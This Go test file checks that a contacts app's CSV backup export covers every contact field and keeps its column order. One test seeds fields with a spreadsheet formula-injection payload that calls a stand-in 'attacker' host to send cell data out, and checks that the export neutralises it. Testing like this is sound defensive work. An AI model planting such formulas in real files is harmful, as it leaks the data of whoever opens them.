package controllers

// Issues #4090 and #4097: the flat CSV backup (`GET /export`) must carry every
// canonical Contact field (issue #4090) and its header row must stay fully
// accounted for by the import wizard's suggested mappings or a named loss
// (issue #4097). These tests pin both halves against the real migrated schema
// and the production export handler.

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"reflect"
	"testing"

	"mycorrhizal/models"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// csvExportedContactFields maps a models.Contact field to the fixed CONTACTS
// header that carries it in the CSV backup. Every exported field of the model
// must be classified here or in csvExcludedContactFields; a new field fails
// TestExportCSV_CompletenessCoversEveryContactField until its author decides.
var csvExportedContactFields = map[string]string{
	"ID":                 "ID",
	"CreatedAt":          "Created At",
	"UpdatedAt":          "Updated At",
	"Firstname":          "Firstname",
	"Lastname":           "Lastname",
	"Nickname":           "Nickname",
	"Gender":             "Gender",
	"Email":              "Email",
	"Phone":              "Phone",
	"Birthday":           "Birthday",
	"Address":            "Address",
	"HowWeMet":           "How We Met",
	"WorkInformation":    "Work Information",
	"ContactInformation": "Contact Information",
	"Circles":            "Circles",
	"Emails":             "Emails JSON",
	"Phones":             "Phones JSON",
	"Addresses":          "Addresses",
	"URLs":               "URLs JSON",
	"IMPPs":              "IMPPs JSON",
	"Prefix":             "Prefix",
	"MiddleName":         "Middle Name",
	"Suffix":             "Suffix",
	"Organization":       "Organization",
	"Department":         "Department",
	"JobTitle":           "Job Title",
	"Role":               "Role",
	"Anniversary":        "Anniversary",
	"Archived":           "Archived",
	"IsFavorite":         "Favorite",
	"Ambient":            "Ambient",
	"TargetCloseness":    "Target Closeness",
}

// csvExcludedContactFields names every models.Contact field the flat CSV
// deliberately does not carry as a CONTACTS cell, with the reason. Some live
// in their own export sections; others are derived/index data or belong to
// the re-importable account bundle instead.
var csvExcludedContactFields = map[string]string{
	"DeletedAt":        "soft-delete marker; tombstoned contacts are not exported",
	"UserID":           "user scope; the export is already scoped to the caller",
	"Photo":            "profile photo path; profile photos are not included in the CSV backup (docs/settings.md)",
	"PhotoThumbnail":   "profile photo data; profile photos are not included in the CSV backup (docs/settings.md)",
	"Activities":       "exported in the ACTIVITIES section",
	"Notes":            "exported in the NOTES section",
	"Reminders":        "exported in the REMINDERS section",
	"ImportedTags":     "transient import staging (`gorm:\"-\"`); real tags are exported in the Tags column",
	"VCardUID":         "internal stable UID; other sections reference contacts by ID/name",
	"VCardExtra":       "legacy unmapped-vCard blob; the account bundle carries it",
	"ETag":             "derived sync token (ADR 0006)",
	"MainImageID":      "gallery image pointer; images are not included in the CSV backup",
	"Revision":         "derived write counter (ADR 0006)",
	"Card":             "nested neutral model; canonical scalar/multi-value columns carry its flat fields and the account bundle carries the Card",
	"CRM":              "nested neutral envelope; Periods is carried by the Periods column and the account bundle carries the envelope",
	"Passthrough":      "unmapped external property blob; the account bundle carries it",
	"FN":               "derived projection scalar",
	"Org":              "derived projection scalar",
	"AddressesFlat":    "derived search index",
	"PhonesNormalized": "derived search index",
	"SortName":         "derived sort key",
}

func csvExportBody(t *testing.T, router http.Handler) string {
	t.Helper()
	req, _ := http.NewRequest(http.MethodGet, "/export", nil)
	w := httptest.NewRecorder()
	router.ServeHTTP(w, req)
	require.Equal(t, http.StatusOK, w.Code, w.Body.String())
	return w.Body.String()
}

func visitContactFields(typ reflect.Type, fn func(name string)) {
	for i := 0; i < typ.NumField(); i++ {
		field := typ.Field(i)
		if !field.IsExported() {
			continue
		}
		if field.Anonymous && field.Type.Kind() == reflect.Struct {
			visitContactFields(field.Type, fn)
			continue
		}
		fn(field.Name)
	}
}

// TestExportCSV_CompletenessCoversEveryContactField is the issue #4090
// completeness net: reflecting over models.Contact catches the next canonical
// field even if someone forgets to extend the export.
func TestExportCSV_CompletenessCoversEveryContactField(t *testing.T) {
	_, router := setupRouter(t)
	router.GET("/export", ExportData)

	headers, _ := parseCSVContactSection(t, csvExportBody(t, router))
	headerSet := make(map[string]bool, len(headers))
	for _, h := range headers {
		headerSet[h] = true
	}

	seen := make(map[string]bool)
	visitContactFields(reflect.TypeOf(models.Contact{}), func(name string) {
		seen[name] = true
		if header, ok := csvExportedContactFields[name]; ok {
			assert.Truef(t, headerSet[header],
				"models.Contact.%s is mapped to CSV header %q but the export does not emit it", name, header)
			return
		}
		reason, ok := csvExcludedContactFields[name]
		require.Truef(t, ok,
			"models.Contact.%s is neither exported in the CSV CONTACTS section nor excluded here with a reason; issue #4090 requires every canonical contact field to be carried", name)
		assert.NotEmptyf(t, reason, "models.Contact.%s exclusion must state a reason", name)
	})

	for name := range csvExportedContactFields {
		assert.Truef(t, seen[name], "csvExportedContactFields names unknown models.Contact field %q", name)
	}
	for name := range csvExcludedContactFields {
		assert.Truef(t, seen[name], "csvExcludedContactFields names unknown models.Contact field %q", name)
	}
}

func TestExportCSV_CarriesEveryCanonicalContactField(t *testing.T) {
	db, router := setupRouter(t)
	router.GET("/export", ExportData)

	var user models.User
	require.NoError(t, db.First(&user).Error)

	closeness := "close"
	def := models.FieldDefinition{
		UserID:      user.ID,
		Label:       "Pet Peeve",
		Key:         "pet_peeve",
		Target:      "contact",
		Type:        "string",
		Projection:  "vcard:X-PET_PEEVE",
		Sensitivity: "normal",
	}
	require.NoError(t, db.Create(&def).Error)

	contact := models.Contact{
		UserID:             user.ID,
		Firstname:          "Ada",
		Lastname:           "Lovelace",
		Nickname:           "The Enchantress of Numbers",
		Gender:             "female",
		Email:              "ada@example.com",
		Phone:              "+44 20 7946 0958",
		Birthday:           "1815-12-10",
		Address:            "1 St James Square",
		HowWeMet:           "Through the Analytical Engine project",
		WorkInformation:    "Analyst",
		ContactInformation: "Prefers written correspondence",
		Circles:            []string{"work"},
		Ambient:            true,
		Prefix:             "Countess",
		MiddleName:         "Augusta",
		Suffix:             "OL",
		Organization:       "Analytical Engine Co.",
		Department:         "Research",
		JobTitle:           "Mathematician",
		Role:               "Author",
		Anniversary:        "1835-07-08",
		Archived:           true,
		IsFavorite:         true,
		TargetCloseness:    &closeness,
		Emails: []models.ContactEmail{
			{Type: "work", Value: "ada@example.com"},
			{Type: "home", Value: "ada@home.example"},
		},
		Phones: []models.ContactPhone{
			{Type: "cell", Value: "+44 20 7946 0958"},
			{Type: "home", Value: "+44 20 7946 0000"},
		},
		URLs: []models.ContactURL{
			{Type: "work", Value: "https://ada.example"},
			{Type: "home", Value: "https://home.example"},
		},
		IMPPs: []models.ContactIMPP{
			{Type: "matrix", Value: "https://matrix.to/#/@ada:example.org"},
		},
	}
	require.NoError(t, db.Create(&contact).Error)

	var stored models.Contact
	require.NoError(t, db.First(&stored, contact.ID).Error)

	headers, rows := parseCSVContactSection(t, csvExportBody(t, router))

	preExisting := []string{
		"ID", "Firstname", "Lastname", "Nickname", "Gender", "Email", "Phone",
		"Birthday", "Address", "How We Met", "Food Preference", "Work Information",
		"Contact Information", "Circles", "Tags", "Periods", "Ambient", "Created At", "Updated At",
		"Addresses", "Address Sensitivities", "Address Coordinates", "Target Closeness",
	}
	newColumns := []string{
		"Prefix", "Middle Name", "Suffix", "Organization", "Department", "Job Title",
		"Role", "Anniversary", "Archived", "Favorite",
		"Emails JSON", "Phones JSON", "URLs JSON", "IMPPs JSON",
	}
	require.GreaterOrEqual(t, len(headers), len(preExisting)+len(newColumns)+1,
		"headers must contain every pre-existing, new and custom-field column: %v", headers)
	assert.Equal(t, preExisting, headers[:len(preExisting)], "the pre-existing CONTACTS column order must not change")
	assert.Equal(t, newColumns, headers[len(preExisting):len(preExisting)+len(newColumns)],
		"the #4090 columns must follow Target Closeness and precede custom-field columns")
	assert.Equal(t, "Pet Peeve", headers[len(preExisting)+len(newColumns)],
		"custom fields must stay after the fixed columns")

	var rec csvExportContactRecord
	for _, row := range rows {
		if row.id == stored.ID {
			rec = row
			break
		}
	}
	require.NotZero(t, rec.id, "the seeded contact must be exported")

	assert.Equal(t, "Countess", rec.fields["Prefix"])
	assert.Equal(t, "Augusta", rec.fields["Middle Name"])
	assert.Equal(t, "OL", rec.fields["Suffix"])
	assert.Equal(t, "Analytical Engine Co.", rec.fields["Organization"])
	assert.Equal(t, "Research", rec.fields["Department"])
	assert.Equal(t, "Mathematician", rec.fields["Job Title"])
	assert.Equal(t, "Author", rec.fields["Role"])
	assert.Equal(t, "1835-07-08", rec.fields["Anniversary"])
	assert.Equal(t, "true", rec.fields["Archived"])
	assert.Equal(t, "true", rec.fields["Favorite"])

	decode := func(header string, out any) {
		t.Helper()
		raw := rec.fields[header]
		require.NotEmptyf(t, raw, "%s must carry a compact JSON array", header)
		assert.NotContainsf(t, raw, "\n", "%s must be compact JSON", header)
		require.NoErrorf(t, json.Unmarshal([]byte(raw), out), "%s must decode as JSON: %q", header, raw)
	}
	var emails []models.ContactEmail
	decode("Emails JSON", &emails)
	assert.Equal(t, stored.Emails, emails)
	var phones []models.ContactPhone
	decode("Phones JSON", &phones)
	assert.Equal(t, stored.Phones, phones)
	var urls []models.ContactURL
	decode("URLs JSON", &urls)
	assert.Equal(t, stored.URLs, urls)
	var impps []models.ContactIMPP
	decode("IMPPs JSON", &impps)
	assert.Equal(t, stored.IMPPs, impps)
}

func TestExportCSV_PartialCanonicalFieldsStayAligned(t *testing.T) {
	db, router := setupRouter(t)
	router.GET("/export", ExportData)

	var user models.User
	require.NoError(t, db.First(&user).Error)

	contact := models.Contact{
		UserID:     user.ID,
		Firstname:  "Minimal",
		Lastname:   "Contact",
		MiddleName: "Only",
	}
	require.NoError(t, db.Create(&contact).Error)

	headers, rows := parseCSVContactSection(t, csvExportBody(t, router))
	var rec csvExportContactRecord
	for _, row := range rows {
		if row.id == contact.ID {
			rec = row
			break
		}
	}
	require.NotZero(t, rec.id, "the minimal contact must be exported")
	require.Len(t, rec.fields, len(headers), "the row must align with every header")

	for _, header := range []string{
		"Prefix", "Suffix", "Organization", "Department", "Job Title", "Role", "Anniversary",
	} {
		assert.Emptyf(t, rec.fields[header], "absent %s must be an empty cell", header)
	}
	assert.Equal(t, "Only", rec.fields["Middle Name"])
	assert.Equal(t, "false", rec.fields["Archived"])
	assert.Equal(t, "false", rec.fields["Favorite"])
	for _, header := range []string{"Emails JSON", "Phones JSON", "URLs JSON", "IMPPs JSON"} {
		assert.Emptyf(t, rec.fields[header], "empty %s array must be an empty cell", header)
	}
}

func TestExportCSV_NewTextColumnsNeutralizeFormulas(t *testing.T) {
	db, router := setupRouter(t)
	router.GET("/export", ExportData)

	var user models.User
	require.NoError(t, db.First(&user).Error)

	payload := `=HYPERLINK("http://attacker/?d="&A1,"click")`
	contact := models.Contact{
		UserID:       user.ID,
		Firstname:    "Formula",
		Lastname:     "Fields",
		Prefix:       payload,
		MiddleName:   payload,
		Suffix:       payload,
		Organization: payload,
		Department:   payload,
		JobTitle:     payload,
		Role:         payload,
		Anniversary:  payload,
	}
	require.NoError(t, db.Create(&contact).Error)

	_, rows := parseCSVContactSection(t, csvExportBody(t, router))
	var rec csvExportContactRecord
	for _, row := range rows {
		if row.id == contact.ID {
			rec = row
			break
		}
	}
	require.NotZero(t, rec.id, "the seeded contact must be exported")

	for _, header := range []string{
		"Prefix", "Middle Name", "Suffix", "Organization", "Department", "Job Title", "Role", "Anniversary",
	} {
		assert.Equalf(t, "'"+payload, rec.fields[header], "new text column %q must neutralize a formula", header)
	}
}
